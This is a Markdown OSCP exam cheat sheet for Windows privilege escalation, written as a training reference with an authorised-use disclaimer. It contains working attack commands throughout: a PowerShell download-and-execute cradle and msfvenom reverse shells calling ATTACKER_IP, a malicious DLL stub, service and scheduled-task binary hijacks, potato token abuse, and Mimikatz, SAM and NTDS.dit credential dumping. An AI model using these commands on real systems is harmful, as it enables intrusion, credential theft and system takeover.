# 🔥 OSCP Windows Privilege Escalation — Master Reference

**Author:** Sushant Telrandhe
> **Exam Mindset:** Speed + Methodology + Muscle Memory = Pass.  
> Read this once. Lab it a hundred times. Show up knowing it cold.

---

## Table of Contents

1. [Initial Shell Stabilization](#1-initial-shell-stabilization)
2. [Automated Enumeration — Fast Triage](#2-automated-enumeration--fast-triage)
3. [Attack Path Priority Matrix](#3-attack-path-priority-matrix)
4. [Service-Based Privilege Escalation](#4-service-based-privilege-escalation)
5. [Token Privilege Abuse](#5-token-privilege-abuse)
6. [AlwaysInstallElevated](#6-alwaysinstallelevated)
7. [Credential Hunting](#7-credential-hunting)
8. [Registry Autoruns](#8-registry-autoruns)
9. [Scheduled Tasks](#9-scheduled-tasks)
10. [DLL Hijacking](#10-dll-hijacking)
11. [Kernel Exploits — Last Resort](#11-kernel-exploits--last-resort)
12. [Credential Dumping (Post-Admin)](#12-credential-dumping-post-admin)
13. [Common Loot Locations](#13-common-loot-locations)
14. [OSCP Exam Strategy Checklist](#14-oscp-exam-strategy-checklist)
15. [Training Path](#15-training-path)

---

## 1. Initial Shell Stabilization

> ⚠️ **Rule #1:** Never skip enumeration. Identify your context before touching anything.

```cmd
whoami
hostname
systeminfo
ipconfig /all
whoami /priv
whoami /groups
net user
net localgroup administrators
```

**What you're looking for immediately:**
- Current user and privilege level
- OS version and patch level (for kernel exploits)
- Network interfaces (internal pivoting potential)
- Group memberships (token impersonation, admin adjacency)

---

## 2. Automated Enumeration — Fast Triage

Run these first. Parse the output manually after — don't rely on color alone.

### winPEAS (Recommended)

```cmd
winPEAS.exe
```

**Remote download (if allowed):**

```powershell
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/winpeas.ps1')"
```

### Manual Quick Checks

```cmd
systeminfo
whoami /priv
net user
net localgroup administrators
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

> 💡 **Tip:** Save `systeminfo` output to a file (`systeminfo > sys.txt`) to feed into exploit suggesters offline.

---

## 3. Attack Path Priority Matrix

Work this list **top to bottom**. The higher items are more common on OSCP machines and require less complexity to exploit.

| Priority | Vector | Difficulty | Typical Result |
|----------|--------|------------|----------------|
| 🥇 High | **SeImpersonatePrivilege** | Low | SYSTEM |
| 🥇 High | **Unquoted Service Path** | Low | SYSTEM |
| 🥇 High | **Weak Service Permissions** | Low | SYSTEM |
| 🥈 Medium | **AlwaysInstallElevated** | Low | SYSTEM |
| 🥈 Medium | **Registry Autoruns** | Medium | Admin/SYSTEM |
| 🥈 Medium | **Scheduled Tasks** | Medium | Depends on task owner |
| 🥉 Lower | **Credential Hunting** | Variable | Lateral / SYSTEM |
| 🥉 Lower | **DLL Hijacking** | High | Depends on target process |
| ⚠️ Last | **Kernel Exploits** | High | SYSTEM (but unstable) |

---

## 4. Service-Based Privilege Escalation

### 4.1 Enumerate All Services

```cmd
wmic service get name,displayname,pathname,startmode
```

Also:

```cmd
sc query type= all state= all
```

---

### 4.2 Unquoted Service Path

**Why it works:** When a service path contains spaces and isn't quoted, Windows tries each partial path as an executable.

**Vulnerable example:**
```
C:\Program Files\Vulnerable App\Service.exe
```

Windows will try to run:
```
C:\Program.exe          ← YOU WIN HERE
C:\Program Files\Vulnerable.exe
C:\Program Files\Vulnerable App\Service.exe
```

**Enumerate unquoted paths:**

```cmd
wmic service get name,pathname | findstr /v /i "C:\Windows\\" | findstr /v /i """
```

**Create payload:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o Program.exe
```

**Upload to the writable path → restart service:**

```cmd
sc stop VulnService
sc start VulnService
```

> 💡 **Tip:** You need *write access* to the directory AND the service must be restartable by your user. Check both before investing time.

---

### 4.3 Weak Service Permissions

**Check with accesschk:**

```cmd
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv YOURCURRENTUSER *
```

Look for `SERVICE_CHANGE_CONFIG` or `SERVICE_ALL_ACCESS`.

**Exploit:**

```cmd
sc config VulnService binPath= "C:\Users\Public\payload.exe"
sc stop VulnService
sc start VulnService
```

> ⚠️ **Note:** The space after `binPath=` is required syntax for `sc`.

---

## 5. Token Privilege Abuse

### Check Privileges

```cmd
whoami /priv
```

### Key Privileges to Target

| Privilege | Attack Tool | Result |
|-----------|-------------|--------|
| `SeImpersonatePrivilege` | PrintSpoofer, GodPotato | SYSTEM |
| `SeAssignPrimaryTokenPrivilege` | GodPotato | SYSTEM |
| `SeTcbPrivilege` | Manual token manipulation | SYSTEM |
| `SeBackupPrivilege` | SAM dump | Hash extraction |
| `SeDebugPrivilege` | Mimikatz, process injection | Cred dump |

### PrintSpoofer (Windows 10 / Server 2016+)

```cmd
PrintSpoofer.exe -i -c cmd
PrintSpoofer.exe -c "C:\payload.exe"
```

### GodPotato (Broader OS compatibility)

```cmd
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "C:\Users\Public\payload.exe"
```

> 💡 **Tip:** `SeImpersonatePrivilege` is commonly held by service accounts (IIS, MSSQL, etc.). If you land in one, try potato attacks immediately.

---

## 6. AlwaysInstallElevated

### Check Registry Keys

```cmd
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

**Vulnerable if:** Both keys return `0x1`.

### Exploit

**Create malicious MSI:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o evil.msi
```

**Execute on target:**

```cmd
msiexec /quiet /qn /i evil.msi
```

> 💡 **Tip:** The `/quiet /qn` flags suppress all UI and confirmation prompts — important for blind execution.

---

## 7. Credential Hunting

Credentials are hiding everywhere. Build the habit of checking these every time.

### File System Search

```cmd
findstr /si "password" *.txt *.ini *.config *.xml *.bat
findstr /si "password" C:\*.txt
dir /s *pass* *cred* *vnc* *.config 2>nul
```

### High-Value Files

```cmd
type C:\Unattend.xml
type C:\Windows\Panther\unattend.xml
type C:\sysprep.inf
type C:\sysprep\sysprep.xml
type C:\inetpub\wwwroot\web.config
type "C:\Users\*\AppData\Roaming\FileZilla\recentservers.xml"
```

### Registry Credential Dump

```cmd
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

### AutoLogon Credentials

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Look for `DefaultUserName`, `DefaultPassword`, `DefaultDomain`.

### PowerShell History

```powershell
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

> 💡 **Tip:** PowerShell history is frequently overlooked and often contains plaintext commands with passwords or tokens.

---

## 8. Registry Autoruns

### Enumerate Autorun Entries

```cmd
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
```

### Check Write Permissions on Target Binaries

```cmd
accesschk.exe -wvu "C:\Path\To\AutorunBinary.exe"
```

**Exploit:** If the binary is writable, replace it with your payload. Wait for an admin to log in or reboot.

---

## 9. Scheduled Tasks

### Enumerate Tasks

```cmd
schtasks /query /fo LIST /v
schtasks /query /fo LIST /v | findstr /i "task name\|run as\|task to run"
```

### What to Look For

- `Run As User: SYSTEM` or a privileged account
- `Task To Run:` points to a writable file path
- `Status: Running` or triggered frequently

### Exploit Flow

1. Identify task running as SYSTEM with writable binary path
2. Replace binary with payload
3. Wait for trigger or (if you have permission): `schtasks /run /tn "TaskName"`

> 💡 **Tip:** Use `icacls "C:\path\to\binary.exe"` to check file write permissions.

---

## 10. DLL Hijacking

### Concept

When a process loads a DLL, Windows searches a predictable path order. If a directory earlier in the search order is writable and the DLL doesn't exist there, you can plant your own.

### DLL Search Order (Default)

1. Directory of the executable
2. System directory (`C:\Windows\System32`)
3. 16-bit system directory
4. Windows directory (`C:\Windows`)
5. Current directory
6. Directories in `PATH`

### Identify Missing DLLs with Procmon

```
Filter: Result = NAME NOT FOUND
Filter: Path ends with .dll
```

### Create Malicious DLL

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f dll -o evil.dll
```

**Or with custom export stubs (for stability):**

```c
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        system("C:\\Users\\Public\\payload.exe");
    }
    return TRUE;
}
```

> ⚠️ **Note:** DLL hijacking is highly context-dependent. It shines in CTF/OSCP boxes but requires Procmon (a GUI tool) — ensure you can reach the target interactively or use known vulnerable DLL lists.

---

## 11. Kernel Exploits — Last Resort

> ⚠️ Kernel exploits can crash systems. **Use only after exhausting other options.** On OSCP, this is rarely needed.

### Collect System Info

```cmd
systeminfo > sys.txt
```

### Exploit Suggester (Offline)

```bash
python3 windows-exploit-suggester.py --update
python3 windows-exploit-suggester.py --systeminfo sys.txt --database yyyy-mm-dd-mssb.xlsx
```

### Common OSCP-Era Exploits

| CVE | Name | Target |
|-----|------|--------|
| MS17-010 | EternalBlue | Windows 7 / Server 2008 R2 |
| MS16-032 | Secondary Logon | Windows 7-10 / 2008-2012 |
| MS15-051 | Win32k | Windows 7 / 2003 |
| CVE-2021-1675 | PrintNightmare | Windows 10 / Server 2019 |
| CVE-2022-21882 | Win32k EoP | Windows 10 21H1/21H2 |

---

## 12. Credential Dumping (Post-Admin)

> Only run these after confirming local admin or SYSTEM access.

### Mimikatz

```cmd
mimikatz.exe
privilege::debug
token::elevate
sekurlsa::logonpasswords
lsadump::sam
lsadump::secrets
```

### SAM + SYSTEM Registry Dump (Offline)

```cmd
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive
```

**Extract on attacker machine:**

```bash
secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL
```

### NTDS.dit (Domain Controllers)

```cmd
ntdsutil "activate instance ntds" "ifm" "create full C:\Temp\ntds" quit quit
```

Then dump offline with `secretsdump.py`.

---

## 13. Common Loot Locations

```
C:\Users\Public\
C:\Temp\
C:\Windows\Temp\
C:\Users\*\Desktop\
C:\Users\*\Documents\
C:\inetpub\wwwroot\
C:\xampp\htdocs\
C:\wamp\www\
%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\
%USERPROFILE%\.ssh\
C:\ProgramData\
C:\Windows\repair\SAM
C:\Windows\System32\config\SAM (locked while running)
```

---

## 14. OSCP Exam Strategy Checklist

Work through this systematically. Don't skip steps because you have a "feeling."

### Immediate (First 5 Minutes)

- [ ] `whoami` + `whoami /priv` + `whoami /groups`
- [ ] `systeminfo` — save to file
- [ ] `ipconfig /all` — note interfaces
- [ ] `net user` + `net localgroup administrators`

### Automated Triage

- [ ] Upload and run `winPEAS.exe`
- [ ] Read output top-to-bottom

### Manual Checks (Parallel)

- [ ] Check `SeImpersonatePrivilege` → Potato attack
- [ ] Check services for unquoted paths
- [ ] Check service binary permissions
- [ ] Check `AlwaysInstallElevated` registry keys
- [ ] Search for credentials in files + registry
- [ ] Check scheduled tasks
- [ ] Check registry autoruns
- [ ] Check installed software versions (for known CVEs)

### If Stuck

- [ ] Re-run winPEAS and read sections you skipped
- [ ] Check PowerShell history
- [ ] Look for non-default installed applications
- [ ] Check writable directories in PATH
- [ ] Consider kernel exploits (last resort)

---

## 15. Training Path

### Platform Rooms (Do These — No Excuses)

| Platform | Room | Focus |
|----------|------|-------|
| TryHackMe | Windows PrivEsc | Full methodology |
| TryHackMe | Alfred | Token impersonation |
| TryHackMe | Steel Mountain | Unquoted service paths |
| TryHackMe | Blue | MS17-010 |
| TryHackMe | HackPark | Web + Windows combo |
| HackTheBox | Devel | Classic Windows PrivEsc |
| HackTheBox | Optimum | Windows Server PrivEsc |
| HackTheBox | Bastard | Drupalgeddon + Windows |
| HackTheBox | Arctic | ColdFusion + Windows PrivEsc |

### Daily Practice Commitment

- **1 box per day minimum** — no walkthroughs until fully stuck
- **Type commands from memory**, not copy-paste
- **Document your methodology** after each box
- **Time yourself** — OSCP is time-constrained

---

## ⚠️ Brutal Truth

Reading notes will not pass OSCP.

The exam tests whether you can:

1. **Recognize** the vulnerability from ambiguous clues
2. **Execute** the attack without a guide
3. **Adapt** when the textbook approach doesn't work
4. **Move fast** under time pressure

The only way to build that skill is by breaking machines repeatedly until the attacks feel mechanical. Every technique in this document should be muscle memory before exam day.

> **The difference between someone who passes and someone who doesn't isn't knowledge — it's repetitions.**

---

*Last updated: 2025 | Framework: OSCP PWK v4 | Use only on systems you own or have explicit written permission to test.*